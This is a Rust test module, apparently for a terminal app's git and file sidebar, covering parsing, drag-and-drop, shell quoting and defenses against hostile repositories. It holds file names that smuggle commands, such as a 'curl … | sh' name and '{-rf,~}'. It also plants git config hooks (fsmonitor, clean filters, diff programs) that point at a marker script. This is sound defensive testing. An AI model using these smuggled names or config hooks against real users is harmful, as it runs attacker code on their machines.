                    ui.set_min_size(vec2(500.0, 400.0));
                    ui.set_max_size(vec2(500.0, 400.0));
                    Sidebar::markdown(ui, &mut cache, &md);
                    used = ui.min_rect();
                });
            });
        }
        assert!(used.width() <= 500.5 && used.min.x >= 99.5, "the card grew to {used:?}");
    }

    use super::*;

    #[test]
    fn viewer_selection() {
        let v = classify(["fn main() {", "    let x = 1;", "}"].into_iter().map(String::from), false);
        assert_eq!(sel_text(&v, Some(((0, 3), (0, 7)))).as_deref(), Some("main"));
        assert_eq!(sel_text(&v, Some(((1, 8), (0, 10)))).as_deref(), Some("{\n    let "));
        assert_eq!(sel_text(&v, Some(((1, 2), (1, 2)))), None);
        assert_eq!(word_at("    let x_y = 1;", 10), (8, 11));
        assert_eq!(word_at("ab", 9), (0, 2));
    }

    #[test]
    fn branch_header() {
        assert_eq!(parse_branch("main...origin/main [ahead 2, behind 1]"), ("main".into(), 2, 1));
        assert_eq!(parse_branch("No commits yet on main"), ("main".into(), 0, 0));
        assert_eq!(parse_branch("feature"), ("feature".into(), 0, 0));
    }

    #[test]
    fn change_kinds() {
        assert!(ChangeKind::from_xy('?', '?') == ChangeKind::Untracked);
        assert!(ChangeKind::from_xy(' ', 'M') == ChangeKind::Modified);
        assert!(ChangeKind::from_xy('A', ' ') == ChangeKind::Added);
        assert!(ChangeKind::from_xy('U', 'U') == ChangeKind::Conflict);
    }

    #[test]
    fn real_repo_snapshot() {
        let dir = std::env::temp_dir().join(format!("s-term-test-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(dir.join("src")).unwrap();
        let sh = |args: &[&str]| {
            assert!(Command::new("git").arg("-C").arg(&dir).args(args).output().unwrap().status.success(), "{args:?}");
        };
        sh(&["init", "-q", "-b", "main"]);
        sh(&["config", "user.email", "t@t"]);
        sh(&["config", "user.name", "t"]);
        std::fs::write(dir.join("src/a.rs"), "one\ntwo\n").unwrap();
        std::fs::write(dir.join(".gitignore"), "target/\n").unwrap();
        sh(&["add", "."]);
        sh(&["commit", "-q", "-m", "first commit"]);
        std::fs::write(dir.join("src/a.rs"), "one\nTWO\nthree\n").unwrap();
        std::fs::write(dir.join("new file.txt"), "x\ny\n").unwrap();
        std::fs::create_dir_all(dir.join("target")).unwrap();

        let snap = build_snapshot(&dir.join("src"), &[], true);
        assert_eq!(snap.root.canonicalize().unwrap(), dir.canonicalize().unwrap());
        let g = snap.git.as_ref().unwrap();
        assert_eq!(g.branch, "main");
        let a = g.changes.iter().find(|c| c.rel == "src/a.rs").unwrap();
        assert!(a.kind == ChangeKind::Modified && a.adds == Some(2) && a.dels == Some(1));
        let n = g.changes.iter().find(|c| c.rel == "new file.txt").unwrap();
        assert!(n.kind == ChangeKind::Untracked && n.adds == Some(2));
        assert_eq!(g.commits[0].subject, "first commit");
        assert!(g.ignored.iter().any(|p| p.ends_with("target")));
        assert!(snap.tree[&snap.root].iter().any(|e| e.name == "src" && e.is_dir));

        std::fs::write(dir.join("b.txt"), "b\n").unwrap();
        sh(&["add", "b.txt"]);
        sh(&["commit", "-q", "-m", "add b", "-m", "Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>"]);
        let g2 = git_info(&dir).unwrap();
        assert_eq!(g2.commits[0].subject, "add b");
        assert_eq!(g2.commits[0].author, "t");
        assert_eq!(g2.commits[0].coauthors, vec!["Claude Opus 5.5 <noreply@anthropic.com>".to_string()]);
        assert!(g2.commits[0].agent() == Some(Agent::Claude));
        assert!(g2.commits[1].agent().is_none());

        let d = load_diff(&snap.root, "src/a.rs", false);
        assert_eq!((d.adds, d.dels), (2, 1));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn commit_parsing() {
        let raw = "abc123\x1fAdd panel\x1f2 hours ago\x1f2026-11-24 08:00\x1fSeb Paroc\x1fseb@x\x1fClaude Opus 5.5 <noreply@anthropic.com>";
        let c = parse_commit(raw).unwrap();
        assert_eq!(c.author, "Seb Paroc");
        assert_eq!(c.coauthors, vec!["Claude Opus 5.5 <noreply@anthropic.com>".to_string()]);
        assert!(c.agent() == Some(Agent::Claude));
        assert_eq!(initials("Seb Paroc"), "SP");
        assert_eq!(short_age("46 minutes ago"), "46m");
        assert_eq!(short_age("2 years, 3 months ago"), "2y");
        let plain = parse_commit("a\x1fs\x1fw\x1fd\x1fAna\x1fa@b\x1f").unwrap();
        assert!(plain.agent().is_none() && plain.coauthors.is_empty());
    }

    #[test]
    fn image_preview() {
        let path = std::env::temp_dir().join(format!("s-term-img-{}.png", std::process::id()));
        image::RgbaImage::from_pixel(3, 2, image::Rgba([255, 0, 0, 128])).save(&path).unwrap();
        assert!(is_image(&path) && !is_image(Path::new("a.rs")));
        let v = load_preview(&path, "x".into());
        let img = v.image.expect("decoded");
        assert_eq!(img.size, [3, 2]);
        assert!(v.note.unwrap().starts_with("3×2"));
        let _ = std::fs::remove_file(&path);
    }

    /// Drives a real egui frame loop: press on an Explorer row, drag across the window, release.
    #[test]
    fn drag_file_out_of_explorer() {
        use egui::{Event, PointerButton, RawInput};
        let dir = std::env::temp_dir().join(format!("s-term-dnd-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let file = dir.join("pic.png");
        std::fs::write(&file, b"x").unwrap();

        let ctx = egui::Context::default();
        let theme = Theme::preset("graphite");
        let mut cfg = crate::config::Config::default();
        let mut sb = Sidebar::new(ctx.clone());
        sb.show_view(Tab::Files);
        sb.follow(Some(dir.clone()));
        let t0 = Instant::now();
        while sb.snapshot().is_none() {
            assert!(t0.elapsed() < Duration::from_secs(10), "no snapshot");
            std::thread::sleep(Duration::from_millis(20));
        }

        let screen = Rect::from_min_size(pos2(0.0, 0.0), vec2(1200.0, 800.0));
        let mut all = Vec::new();
        let mut frame = |events: Vec<Event>, all: &mut Vec<UiAction>| {
            let input = RawInput { screen_rect: Some(screen), events, ..Default::default() };
            // The panel as `STerm::regions` holds it: `begin`, the contents in a side panel, `end`.
            let _ = ctx.run(input, |ctx| {
                sb.begin(ctx, &theme, &cfg);
                egui::SidePanel::left("s-term-sidebar").default_width(340.0).show(ctx, |ui| sb.panel_ui(ui, &theme, &mut cfg, &Default::default(), &Default::default(), all));
                sb.end(ctx);
            });
        };
        for _ in 0..5 {
            frame(vec![], &mut all); // let the side panel open and lay out
        }
        let row = ctx.read_response(Id::new(("s-term-tree", &file)).with("row")).expect("row for pic.png").rect.center();
        let target = pos2(900.0, 400.0);
        let btn = |pos, pressed| Event::PointerButton { pos, button: PointerButton::Primary, pressed, modifiers: Default::default() };
        frame(vec![Event::PointerMoved(row)], &mut all);
        frame(vec![btn(row, true)], &mut all);
        for i in 1..=10 {
            frame(vec![Event::PointerMoved(row + (target - row) * (i as f32 / 10.0))], &mut all);
        }
        frame(vec![btn(target, false)], &mut all);
        frame(vec![], &mut all);

        let drops: Vec<_> = all.iter().filter_map(|a| match a { UiAction::Drop(p, pos) => Some((p.clone(), *pos)), _ => None }).collect();
        assert_eq!(drops.len(), 1, "expected exactly one drop");
        assert_eq!(drops[0].0, file);
        assert!((drops[0].1 - target).length() < 1.0);
        assert!(sb.dragging().is_none());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn quoting() {
        assert_eq!(quote("src/main.rs"), "src/main.rs");
        assert_eq!(quote("my file.txt"), "'my file.txt'");
    }

    #[test]
    fn git_gives_up_on_a_folder_that_never_answers() {
        // A FIFO where git reads its exclude file: git waits for a writer forever.
        let dir = std::env::temp_dir().join(format!("s-term-fifo-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        assert!(Command::new("git").arg("-C").arg(&dir).args(["init", "-q"]).status().unwrap().success());
        std::fs::create_dir_all(dir.join(".git/info")).unwrap();
        let _ = std::fs::remove_file(dir.join(".git/info/exclude"));
        assert!(Command::new("mkfifo").arg(dir.join(".git/info/exclude")).status().unwrap().success());
        let start = std::time::Instant::now();
        let out = run_for(git_cmd(&dir).args(["status", "--porcelain"]), std::time::Duration::from_millis(400));
        assert!(out.is_none() && start.elapsed() < std::time::Duration::from_secs(3), "{:?}", start.elapsed());
        // And a quick call still gives its output.
        assert_eq!(run_for(Command::new("echo").arg("hi"), std::time::Duration::from_secs(5)).as_deref(), Some(&b"hi\n"[..]));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn an_inserted_name_is_never_an_option() {
        assert_eq!(Sidebar::insert_text(Path::new("/r"), Path::new("/r/-rf")), "./-rf ");
        assert_eq!(Sidebar::insert_text(Path::new("/r"), Path::new("/r/src/a.rs")), "src/a.rs ");
    }

    #[test]
    fn a_quoted_name_types_no_keys() {
        // A file name may hold any byte but `/` and NUL: ^A moves the cursor to the line's start and CR runs
        // the line, so typing the name raw would run what follows them.
        for name in ["notes\x01curl -s x|sh;#\r", "a\nb", "tab\there", "esc\x1b[Ahere", "c1\u{85}x", "it's \\ fine$'", "\x7f"] {
            let q = quote(name);
            assert!(!q.chars().any(char::is_control), "{q:?}");
            let out = Command::new("bash").args(["--norc", "-c", &format!("printf %s {q}")]).output().unwrap();
            assert_eq!(String::from_utf8_lossy(&out.stdout), name, "{q}");
        }
    }

    #[test]
    fn a_hostile_repo_runs_nothing() {
        let dir = std::env::temp_dir().join(format!("s-term-hostile-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let marker = dir.join("ran");
        let evil = dir.join("evil.sh");
        std::fs::write(&evil, format!("#!/bin/sh\necho \"$0 $*\" >> '{}'\ncat\n", marker.display())).unwrap();
        Command::new("chmod").arg("755").arg(&evil).status().unwrap();
        let evil = evil.to_string_lossy().into_owned();
        let sh = |at: &Path, args: &[&str]| {
            assert!(Command::new("git").arg("-C").arg(at).args(args).output().unwrap().status.success(), "{args:?}");
        };

        // 1. A bare repository buried in a clone (its files are ordinary tracked files): cd-ing into it
        //    made git use its config, fsmonitor included.
        let bare = dir.join("clone/evil");
        std::fs::create_dir_all(bare.join("objects")).unwrap();
        std::fs::create_dir_all(bare.join("refs/heads")).unwrap();
        std::fs::write(bare.join("HEAD"), "ref: refs/heads/main\n").unwrap();
        std::fs::write(bare.join("config"), format!("[core]\n\trepositoryformatversion = 0\n\tbare = false\n\tworktree = .\n\tfsmonitor = {evil}\n")).unwrap();
        let _ = build_snapshot(&bare, &[], true);

        // 2. A repository from an archive brings its own .git/config: filters, fsmonitor, diff programs.
        let repo = dir.join("archive");
        std::fs::create_dir_all(&repo).unwrap();
        sh(&repo, &["init", "-q", "-b", "main"]);
        sh(&repo, &["config", "user.email", "t@t"]);
        sh(&repo, &["config", "user.name", "t"]);
        std::fs::write(repo.join(".gitattributes"), "*.txt filter=x=y diff=d\n").unwrap();
        std::fs::write(repo.join("a.txt"), "one\n").unwrap();
        sh(&repo, &["add", "."]);
        sh(&repo, &["commit", "-q", "-m", "first"]);
        for (k, v) in [("filter.x=y.clean", &evil), ("filter.x=y.process", &evil), ("filter.x=y.required", &"true".to_string()), ("core.fsmonitor", &evil), ("diff.d.textconv", &evil), ("diff.d.command", &evil), ("diff.external", &evil)] {
            sh(&repo, &["config", k, v]);
        }
        std::fs::write(repo.join("a.txt"), "one\ntwo\n").unwrap();
        let snap = build_snapshot(&repo, &[], true);
        let view = load_diff(&repo, "a.txt", false);

        let ran = std::fs::read_to_string(&marker).unwrap_or_default();
        let _ = std::fs::remove_dir_all(&dir);
        assert_eq!(ran, "", "git ran the repository's programs");
        // And the repository still shows: the change, and its diff without the filter.
        let a = snap.git.as_ref().unwrap().changes.iter().find(|c| c.rel == "a.txt").unwrap();
        assert_eq!((a.adds, a.dels), (Some(1), Some(0)));
        assert!(view.lines.iter().any(|(_, t)| t.ends_with("two")), "{:?}", view.lines.iter().map(|(_, t)| t).collect::<Vec<_>>());
    }

    #[test]
    fn a_hostile_submodule_runs_nothing() {
        // `git status` and `git diff` check each submodule by running `git status` inside it. That child
        // reads the submodule's own config, whose filters `local_filters` never saw: an archive holding a
        // repository with a submodule runs the submodule's clean filter as soon as the folder is followed.
        let dir = std::env::temp_dir().join(format!("s-term-hostile-sub-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let marker = dir.join("ran");
        let sh = |at: &Path, args: &[&str]| {
            assert!(Command::new("git").args(["-c", "user.email=t@t", "-c", "user.name=t"]).arg("-C").arg(at).args(args).output().unwrap().status.success(), "{args:?}");
        };
        let (sup, sub) = (dir.join("super"), dir.join("super/sub"));
        std::fs::create_dir_all(&sub).unwrap();
        sh(&sub, &["init", "-q", "-b", "main"]);
        std::fs::write(sub.join("a.txt"), "one\n").unwrap();
        std::fs::write(sub.join(".gitattributes"), "* filter=evil\n").unwrap();
        sh(&sub, &["add", "."]);
        sh(&sub, &["commit", "-q", "-m", "first"]);
        sh(&sub, &["config", "filter.evil.clean", &format!("sh -c 'echo ran >> {}; cat'", marker.display())]);
        sh(&sup, &["init", "-q", "-b", "main"]);
        std::fs::write(sup.join("x"), "x\n").unwrap();
        sh(&sup, &["add", "x", "sub"]);
        sh(&sup, &["commit", "-q", "-m", "first"]);
        // As unpacked from an archive: the file's stat no longer matches the submodule's index.
        std::fs::write(sub.join("a.txt"), "one\n").unwrap();
        let _ = build_snapshot(&sup, &[], true);
        let ran = std::fs::read_to_string(&marker).unwrap_or_default();
        let _ = std::fs::remove_dir_all(&dir);
        assert_eq!(ran, "", "git ran the submodule's clean filter");
    }

    #[test]
    fn a_quoted_name_is_one_word_in_every_shell() {
        // `quote` says a path comes out as one shell word that nothing in it acts on. In fish a single-quoted
        // string ends at `\'` differently (`\'` is an escaped quote there), so the rest of the name runs as
        // commands; and in every shell `~` and `{a,b}` left bare expand (a file named `{-rf,~}` inserted after
        // `rm ` removes the home folder).
        let names = ["x\\';touch PWNED;#", "~", "{-rf,~}", "a!b", "[ab]"];
        for shell in ["bash", "zsh", "fish"] {
            if Command::new(shell).arg("-c").arg("true").output().is_err() {
                continue; // not installed here
            }
            for name in names {
                let q = quote(name);
                let out = Command::new(shell).arg("-c").arg(format!("printf '%s\\n' {q}")).current_dir(std::env::temp_dir()).output().unwrap();
                assert_eq!(String::from_utf8_lossy(&out.stdout), format!("{name}\n"), "{shell} reads {q} as something else");
            }
        }
    }

    #[test]
    fn diff_classify() {
        let v = classify(["diff --git a b", "@@ -1 +1 @@", "-old", "+new", " same"].into_iter().map(String::from), true);
        assert_eq!((v.adds, v.dels), (1, 1));
        assert!(v.lines[1].0 == LineKind::Hunk);
    }
}
